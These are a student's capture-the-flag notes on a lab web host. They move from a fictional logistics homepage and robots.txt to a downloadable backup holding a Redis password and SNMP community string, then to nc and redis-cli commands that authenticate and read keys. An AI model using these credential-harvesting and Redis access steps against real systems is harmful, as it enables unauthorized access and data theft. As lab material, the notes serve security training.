# http://10.110.3.72:8074/
## CWEs: CWE-200, CWE-209, CWE-284, CWE-497, CWE-538, CWE-548
explored with inspect element

curl -si http://10.110.3.72:8074/
```
HTTP/1.1 200 OK
Server: nginx/1.22.1
Date: Fri, 13 Nov 2026 13:49:22 GMT
Content-Type: text/html
Content-Length: 2258
Last-Modified: Fri, 13 Nov 2026 12:34:23 GMT
Connection: keep-alive
ETag: "6af703cf-8d2"
Accept-Ranges: bytes

<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Dinastia Logistics ��� Freight, tracked end to end</title>
  <link rel="stylesheet" href="/static/theme.css">
</head>
<body>
  <header class="topbar">
    <div class="brand"><span class="brand-mark">���</span> Dinastia <em>Logistics</em></div>
    <nav class="topnav">
      <a href="/">Home</a>
      <a href="#services">Services</a>
      <a href="mailto:noc@dinastia-logistics.example">Contact</a>
    </nav>
  </header>

  <main class="hero">
    <div class="hero-copy">
      <p class="eyebrow">dinastia logistics �� aveiro hub</p>
      <h1>Freight, <em>tracked</em> end to end.</h1>
      <p class="lede">Dinastia moves palletised freight across the Iberian peninsula
      and keeps every parcel visible from loading dock to doorstep.</p>
      <a class="btn btn-primary" href="#services">Our services</a>
      <a class="btn btn-ghost" href="mailto:sales@dinastia-logistics.example">Talk to sales</a>
    </div>

    <section class="cards" id="services">
      <div class="card">
        <h3>Shipment tracking</h3>
        <p>Real-time parcel visibility for your customers, from pickup to proof of delivery.</p>
      </div>
      <div class="card">
        <h3>Cold-chain monitoring</h3>
        <p>Temperature-compliant transport for perishable and pharmaceutical cargo.</p>
      </div>
      <div class="card">
        <h3>Route optimisation</h3>
        <p>Dispatch planning that cuts empty kilometres across 400+ vehicles.</p>
      </div>
      <div class="card">
        <h3>Customs documentation</h3>
        <p>Cross-border paperwork handled by our in-house clearance team.</p>
      </div>
      <div class="card">
        <h3>EDI integration</h3>
        <p>We plug into your ERP so orders flow without re-keying.</p>
      </div>
      <div class="card">
        <h3>Warehouse fulfilment</h3>
        <p>Cross-docking and short-term storage at the Aveiro and Porto hubs.</p>
      </div>
    </section>
  </main>

  <footer class="footer">
    <span>�� 2026 Dinastia Logistics S.A.</span>
    <span id="utc-clock"></span>
  </footer>
  <script src="/static/app.js"></script>
</body>
</html>
```

http://10.110.3.72:8074/robots.txt
User-agent: *
Disallow: /backup/
Disallow: /status
Sitemap: http://mt1.chal.deti/sitemap.xml

s0@s30:~/Downloads$ tar -xvzf site-backup-2026-11.tar.gz -C /home/student/Downloads/
.env
.bash_history

i think the flag would be inside .env
tar -xzf site-backup-2026-11.tar.gz -C /home/student/Downloads/

~/Downloads$ cat .env 
# Dinastia edge relay ��� deployment secrets (STAFF ONLY)
# rendered from .env.tpl at container start; the tarball under /backup/ is
# rebuilt per start so the password always matches the running redis.
REDIS_PASSWORD=d1nastia-r3dis
SNMP_RO_COMMUNITY=dinastia-ro
NOC_EMAIL=noc@dinastia-logistics.example
RELAY_CHANNEL=stable
DEPLOYED=2026-11-13T12:34Z

s30@s30:~/Downloads$ cat .bash_history 
cd /opt/edge-tools
redis-cli -a d1nastia-r3dis --scan --pattern 'provisioning:*'
redis-cli -a d1nastia-r3dis GET provisioning:last_sync
redis-cli -a d1nastia-r3dis SET provisioning:last_sync "2026-11-08T22:14Z"
./fleet-sync.sh --window 2026-11-16T02:00Z
tar -C /srv/webroot/backup -czf /srv/webroot/backup/site-backup-2026-11.tar.gz .env .bash_history
curl http://admin.mt1.chal.deti/
snmpwalk -v2c -c dinastia-ro udp:dl-edge01:10161 .1.3.6.1.2.1.1
exit
s30@s30:~/Downloads$ 

i found the redis instructions.txt

Redis speaks plain text, so nc is enough. No redis-cli needed.

1. Connect (host and port are the ones you found with your scan):

     nc <host> <port>

   The cursor just waits. That is normal: type commands, press Enter.

2. Log in (use the password you found):

     AUTH <password>

   You should see:  +OK

3. List keys. SCAN returns a few keys at a time:

     SCAN 0
     SCAN 0 MATCH <pattern>*

   Reply format: first the next cursor, then the key names.
   If the cursor is not 0, repeat SCAN with that number:

     SCAN <cursor> MATCH <pattern>*

   When the cursor comes back as 0, you have seen everything.

4. Read a key:

     GET provisioning:flag

5. Leave:

     QUIT      (or press Ctrl+C)

READING THE REPLIES
  +OK        success
$22        the next line is a text value, 22 characters long
  -NOAUTH    you forgot AUTH
  -WRONGPASS wrong password
  -NOPERM    this account is not allowed to run that command

ONE-LINER (no typing in the session)

  printf 'AUTH <password>\r\nSCAN 0\r\nQUIT\r\n' | nc -q1 <host> <port>